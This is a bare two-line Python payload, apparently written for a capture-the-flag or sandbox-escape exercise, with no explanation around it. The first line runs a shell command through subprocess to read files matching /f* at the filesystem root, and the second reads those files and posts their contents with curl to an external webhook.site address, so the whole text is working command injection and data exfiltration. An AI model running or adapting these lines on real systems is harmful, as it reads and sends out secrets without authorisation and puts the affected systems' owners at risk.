print(__import__("subprocess").getoutput("cd / && cat /f*"))
print(__import__("subprocess").getoutput("cd / && curl https://webhook.site/511bed09-ae1f-42cd-b776-2da1eef5ed93/ -d `cat /f*`"))